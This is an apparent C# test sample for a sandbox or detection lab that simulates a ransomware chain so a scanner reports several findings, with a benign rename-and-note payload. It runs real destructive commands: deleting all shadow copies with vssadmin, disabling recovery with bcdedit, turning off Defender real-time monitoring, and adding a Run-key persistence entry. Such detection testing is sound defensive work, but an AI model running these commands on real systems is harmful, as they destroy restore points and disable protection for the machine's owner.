// A full ransomware chain in one sample, so the report shows many findings at once.
// Harmless: it only renames the fake files and leaves a note; the "attacks" below are the real
// commands ransomware uses, but the VM is reset from the clean snapshot after the scan.
// Run as administrator for the full effect (vssadmin, bcdedit and Defender need it); even without
// admin the commands are still recorded and detected.
// Expected findings: Backups/repair off (shadow_delete), Defender tampering, Mass renaming,
// Possible ransom note, Run key persistence.
using System.IO;
using Microsoft.Win32;

static class Program
{
    static void Main()
    {
        Lab.Check();
        // 1. Destroy the ways Windows could restore the files.
        Lab.Run("vssadmin.exe", "delete shadows /all /quiet");
        Lab.Run("bcdedit.exe", "/set {default} recoveryenabled no");
        // 2. Weaken Microsoft Defender.
        Lab.Run("powershell.exe", "-NoProfile -Command Set-MpPreference -DisableRealtimeMonitoring $true");
        // 3. Stay on the PC: start again at every login.
        Registry.SetValue(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
                          "SandboxTest", "notepad.exe");
        // 4. "Encrypt" the files (only renames them) and leave a note.
        Lab.RenameAll(".locked");
        File.WriteAllText(Path.Combine(Lab.Folder, "HOW_TO_DECRYPT_FILES.txt"),
                          "Sandbox test. Nothing is encrypted: remove .locked from the names.");
    }
}
